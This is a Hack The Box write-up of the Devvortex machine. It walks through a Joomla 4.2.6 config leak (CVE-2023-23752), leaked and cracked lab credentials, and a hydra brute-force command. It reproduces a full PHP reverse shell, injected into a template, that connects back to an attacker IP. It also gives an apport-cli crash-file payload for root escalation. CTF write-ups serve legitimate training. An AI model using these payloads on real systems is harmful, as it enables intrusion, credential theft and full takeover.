---
layout: post
title: "HTB Devvortex Write-up"
date: 2026-12-10
description: "A walkthrough of the Devvortex machine, covering a Joomla 4.2.6 unauthenticated info-leak, a template-editor RCE, a bcrypt hash crack, and a privesc via a vulnerable apport-cli sudo rule."
tags: [htb, writeup, linux, joomla, privesc]
categories: [Write-ups]
writeup_id: htb-devvortex
writeup_platform: Hack The Box
writeup_title: Devvortex
writeup_language: en
writeup_difficulty: Easy
writeup_image: assets/img/devvortex-writeups/00-htb-machine-card.png
giscus_comments: true
related_posts: false
---

Author : https://profile.hackthebox.com/profile/019c56c9-a8f8-721d-ad7b-fd7b3dd2f9de?utm_medium=copy_url

Machine_Url : https://app.hackthebox.com/machines/Devvortex

{% include figure.liquid path="assets/img/devvortex-writeups/00-htb-machine-card.png" class="img-fluid rounded z-depth-1" %}

once we have the machind url we can start basic recon with nmap

{% include figure.liquid path="assets/img/devvortex-writeups/01-nmap.png" class="img-fluid rounded z-depth-1" %}

what we know here :

- the taget server operating sys is linux
- the ssh 22 port is open
- the http 80 port is open too
- the host domain name is devvortex.htb

we can start investigation on the http port (the ssh will give us nothing valuable here ) :

te website frontend

{% include figure.liquid path="assets/img/devvortex-writeups/02-frontend-main.png" class="img-fluid rounded z-depth-1" %}

we can start various enemeration like manual enumeration,Directory bruteforcing,vhost discovery,nuclei scane just to have an idea of the attack surface

{% include figure.liquid path="assets/img/devvortex-writeups/03-ffuf-vhost.png" class="img-fluid rounded z-depth-1" %}

we found one vhost : dev.devvortex.htb let's add that vhost in the /etc/hosts file

the frontend look like this

{% include figure.liquid path="assets/img/devvortex-writeups/04-dev-vhost-frontend.png" class="img-fluid rounded z-depth-1" %}

lest's scan the website with nuclei

{% include figure.liquid path="assets/img/devvortex-writeups/05-nuclei-scan.png" class="img-fluid rounded z-depth-1" %}

- we have the terappin vuln : CVE-2023-48795 (but we will not use it now)
- we have the CVE-2023-23752 vuln that affect the target vhost web server
- we have the technologie that run the website and his version : Jomla 4.2.6

let's dig into the second CVEwe found

## Joomla 4.2.6 is vulnerable to CVE-2023-23752

Joomla 4.2.6 falls within the affected range, Joomla 4.0.0 through 4.2.7. The flaw is an improper access check that can allow unauthorized access to web-service endpoints and expose information.

this url http://dev.devvortex.htb/api/index.php/v1/config/application?public=true can leak sensible information about the app configuration or somthing like that

one the url waw open on in a browser i found this

{% include figure.liquid path="assets/img/devvortex-writeups/06-joomla-config-leak.png" class="img-fluid rounded z-depth-1" %}

a potential user and apotential password for the server let's try them on the ssh server : lewis:P4ntherg0t1n5r3c0n##

{% include figure.liquid path="assets/img/devvortex-writeups/07-ssh-lewis-fail.png" class="img-fluid rounded z-depth-1" %}

the creds doesn't work so we will try a bruteforce attack using hydra on the target host using the password we found :

```bash
hydra -L /usr/share/wordlists/rockyou.txt -p 'P4ntherg0t1n5r3c0n##' ssh://$ip
```

in parralel i'll try login on the admin endpoint with the creds i found

{% include figure.liquid path="assets/img/devvortex-writeups/08-joomla-admin-dashboard.png" class="img-fluid rounded z-depth-1" %}

we have a session with that creds let enumerate the server

{% include figure.liquid path="assets/img/devvortex-writeups/09-joomla-users-list.png" class="img-fluid rounded z-depth-1" %}

on the users panel we found another user : logan

so let's try this on the ssh port : logan:P4ntherg0t1n5r3c0n##

{% include figure.liquid path="assets/img/devvortex-writeups/10-ssh-logan-fail.png" class="img-fluid rounded z-depth-1" %}

the login failed

NB : we are admin on the web server

here i think we need to upload a shell to run it and get the shell

{% include figure.liquid path="assets/img/devvortex-writeups/11-system-dashboard-scheduled-tasks.png" class="img-fluid rounded z-depth-1" %}

i will generate a reverse-shell in php (joomla execute only php file as code) via the get request

{% include figure.liquid path="assets/img/devvortex-writeups/12-get-request-task-type.png" class="img-fluid rounded z-depth-1" %}

```php
<?php
// php-reverse-shell - A Reverse Shell implementation in PHP. Comments stripped
// to slim it down. RE: https://raw.githubusercontent.com/pentestmonkey/php-reverse-shell/master/php-reverse-shell.php
// Copyright (C) 2007 pentestmonkey@pentestmonkey.net
set_time_limit (0);
$VERSION = "1.0";
$ip = '10.10.14.171';
$port = 8000;
$chunk_size = 1400;
$write_a = null;
$error_a = null;
$shell = 'uname -a; w; id; sh -i';
$daemon = 0;
$debug = 0;

if (function_exists('pcntl_fork')) {
    $pid = pcntl_fork();

    if ($pid == -1) {
        printit("ERROR: Can't fork");
        exit(1);
    }

    if ($pid) {
        exit(0);  // Parent exits
    }
    if (posix_setsid() == -1) {
        printit("Error: Can't setsid()");
        exit(1);
    }

    $daemon = 1;
} else {
    printit("WARNING: Failed to daemonise.  This is quite common and not fatal.");
}

chdir("/");

umask(0);

// Open reverse connection
$sock = fsockopen($ip, $port, $errno, $errstr, 30);
if (!$sock) {
    printit("$errstr ($errno)");
    exit(1);
}

$descriptorspec = array(
   0 => array("pipe", "r"),  // stdin is a pipe that the child will read from
   1 => array("pipe", "w"),  // stdout is a pipe that the child will write to
   2 => array("pipe", "w")   // stderr is a pipe that the child will write to
);

$process = proc_open($shell, $descriptorspec, $pipes);

if (!is_resource($process)) {
    printit("ERROR: Can't spawn shell");
    exit(1);
}

stream_set_blocking($pipes[0], 0);
stream_set_blocking($pipes[1], 0);
stream_set_blocking($pipes[2], 0);
stream_set_blocking($sock, 0);

printit("Successfully opened reverse shell to $ip:$port");

while (1) {
    if (feof($sock)) {
        printit("ERROR: Shell connection terminated");
        break;
    }

    if (feof($pipes[1])) {
        printit("ERROR: Shell process terminated");
        break;
    }

    $read_a = array($sock, $pipes[1], $pipes[2]);
    $num_changed_sockets = stream_select($read_a, $write_a, $error_a, null);

    if (in_array($sock, $read_a)) {
        if ($debug) printit("SOCK READ");
        $input = fread($sock, $chunk_size);
        if ($debug) printit("SOCK: $input");
        fwrite($pipes[0], $input);
    }

    if (in_array($pipes[1], $read_a)) {
        if ($debug) printit("STDOUT READ");
        $input = fread($pipes[1], $chunk_size);
        if ($debug) printit("STDOUT: $input");
        fwrite($sock, $input);
    }

    if (in_array($pipes[2], $read_a)) {
        if ($debug) printit("STDERR READ");
        $input = fread($pipes[2], $chunk_size);
        if ($debug) printit("STDERR: $input");
        fwrite($sock, $input);
    }
}

fclose($sock);
fclose($pipes[0]);
fclose($pipes[1]);
fclose($pipes[2]);
proc_close($process);

function printit ($string) {
    if (!$daemon) {
        print "$string\n";
    }
}
?>
```

the php file now we need to start a listener with the attacker port in the resverse-shell.php file

once the file is created and the file listener up we we will start a python web server where we can retrieve the reverse-shell file

{% include figure.liquid path="assets/img/devvortex-writeups/13-python-http-server.png" class="img-fluid rounded z-depth-1" %}

we have nothing

the goal with this process was to execute a distant .php file by the joomla php interpreter but the process failed

i think that failed because the the joomla is just getting a file that have a .php inertpreter and whithout this depedance if the execution was succesfull we will have a shell of our own system so i'll priorityze a system where the target file (reverse-shell) is on the target ip server

{% include figure.liquid path="assets/img/devvortex-writeups/14-get-request-task-config.png" class="img-fluid rounded z-depth-1" %}

{% include figure.liquid path="assets/img/devvortex-writeups/15-scheduled-tasks-table.png" class="img-fluid rounded z-depth-1" %}

{% include figure.liquid path="assets/img/devvortex-writeups/16-nc-listener.png" class="img-fluid rounded z-depth-1" %}

JOOMLA is a CMS like wordpress and some of the way attacker get a shell is to ejecting code in a user template so let's try that

{% include figure.liquid path="assets/img/devvortex-writeups/17-system-menu-templates.png" class="img-fluid rounded z-depth-1" %}

{% include figure.liquid path="assets/img/devvortex-writeups/18-templates-atum-list.png" class="img-fluid rounded z-depth-1" %}

this is the all the template files for the admin frontend we can modify the content of the file that is in it

let's try iject our shell in the error.php file

{% include figure.liquid path="assets/img/devvortex-writeups/19-atum-template-files.png" class="img-fluid rounded z-depth-1" %}

{% include figure.liquid path="assets/img/devvortex-writeups/20-error-php-editor.png" class="img-fluid rounded z-depth-1" %}

the target url to run the .php revshell will be : http://dev.devvortex.htb/administrator/templates/atum/error.php

{% include figure.liquid path="assets/img/devvortex-writeups/21-reverse-shell-obtained.png" class="img-fluid rounded z-depth-1" %}

we have the shell let's stabilyse the shell now

before we need to know what version of python is on the target systeme with

```bash
which python
which python2
which python3
```

{% include figure.liquid path="assets/img/devvortex-writeups/22-which-python3.png" class="img-fluid rounded z-depth-1" %}

we have python3 on the host now the command will be

```bash
python3 -c "import pty ; pty.spawn('/bin/bash')"
```

{% include figure.liquid path="assets/img/devvortex-writeups/23-pty-spawn.png" class="img-fluid rounded z-depth-1" %}

we've connected as user puma on the target system

but the stabilization is not finished yet now we need to hit the `Ctrl + Z` key and after that run `stty raw -echo; fg`

{% include figure.liquid path="assets/img/devvortex-writeups/24-shell-stabilized.png" class="img-fluid rounded z-depth-1" %}

now we have a stable shell

let's found that which user have a shell access to the host

```bash
grep bash /etc/passwd
```

{% include figure.liquid path="assets/img/devvortex-writeups/25-grep-bash-passwd.png" class="img-fluid rounded z-depth-1" %}

on the host we have as root :

- logan
- root

on the dev.devvortex endpoint i've found this file

{% include figure.liquid path="assets/img/devvortex-writeups/26-ls-dev-devvortex-dir.png" class="img-fluid rounded z-depth-1" %}

let's see inside

{% include figure.liquid path="assets/img/devvortex-writeups/27-configuration-php.png" class="img-fluid rounded z-depth-1" %}

we have a db called joom that use the creds we found

let's try to connect to it :

```bash
mysql -u lewis -pP4ntherg0t1n5r3c0n## joomla
```

{% include figure.liquid path="assets/img/devvortex-writeups/28-mysql-connected.png" class="img-fluid rounded z-depth-1" %}

we are connected our goal now is to retrieve user logan hash and try decoded it after use the de-hashe password to log as him

now we need to discover all the tables that are in the database with `show tables` command

{% include figure.liquid path="assets/img/devvortex-writeups/29-show-tables.png" class="img-fluid rounded z-depth-1" %}

`our target table will be sd4fg_users`

let'e print out his content

{% include figure.liquid path="assets/img/devvortex-writeups/30-select-users-table.png" class="img-fluid rounded z-depth-1" %}

we have the user logan hash now let's find the hash algorithm and try to break it

{% include figure.liquid path="assets/img/devvortex-writeups/31-hashcat-crack.png" class="img-fluid rounded z-depth-1" %}

loagan password is : tequieromucho let's try to initiate a ssh connection with this information

{% include figure.liquid path="assets/img/devvortex-writeups/32-ssh-logan-success.png" class="img-fluid rounded z-depth-1" %}

we have the session now let's enumarate user permissions

{% include figure.liquid path="assets/img/devvortex-writeups/33-sudo-l.png" class="img-fluid rounded z-depth-1" %}

we have the permission on the host to run as root without providing a password /usr/bin/apport-cli so let's search on web or https://gtfobins.github.io/ if we can exploit that to gain root access

on https://gtfobins.github.io/ i found nothing i can exploit but with some research i found this CVE-2023-1326 you can get the POC here https://github.com/diego-tella/CVE-2023-1326-PoC

## CVE-2023-1326 Description

A privilege escalation attack was found in apport-cli 2.26.0 and earlier which is similar to CVE-2023-26604. If a system is specially configured to allow unprivileged users to run sudo apport-cli, less is configured as the pager, and the terminal size can be set: a local attacker can escalate privilege.

for this i will just use a file with a .crash extension containing this

```python
ProblemType: Bug
ExecutablePath: /usr/bin/file-roller
Stacktrace:
None
CrashDB: {'impl': 'memory', 'crash_config': exec("""
import subprocess
payload_cmd = "pkill -9 apport; gnome-calculator"
subprocess.Popen(payload_cmd, shell=True)
""", {}) }
```

once done i'll run

```bash
sudo /usr/bin/apport-cli -c test.crash
```

{% include figure.liquid path="assets/img/devvortex-writeups/34-apport-cli-menu.png" class="img-fluid rounded z-depth-1" %}

now we wile choose V and and we will have to run the !bash command in the box that will appear once run we will have a root shell

{% include figure.liquid path="assets/img/devvortex-writeups/35-crashdb-bash-escape-1.png" class="img-fluid rounded z-depth-1" %}

{% include figure.liquid path="assets/img/devvortex-writeups/36-crashdb-bash-escape-2.png" class="img-fluid rounded z-depth-1" %}

{% include figure.liquid path="assets/img/devvortex-writeups/37-root-shell.png" class="img-fluid rounded z-depth-1" %}

we are roooot !!!!
</content>
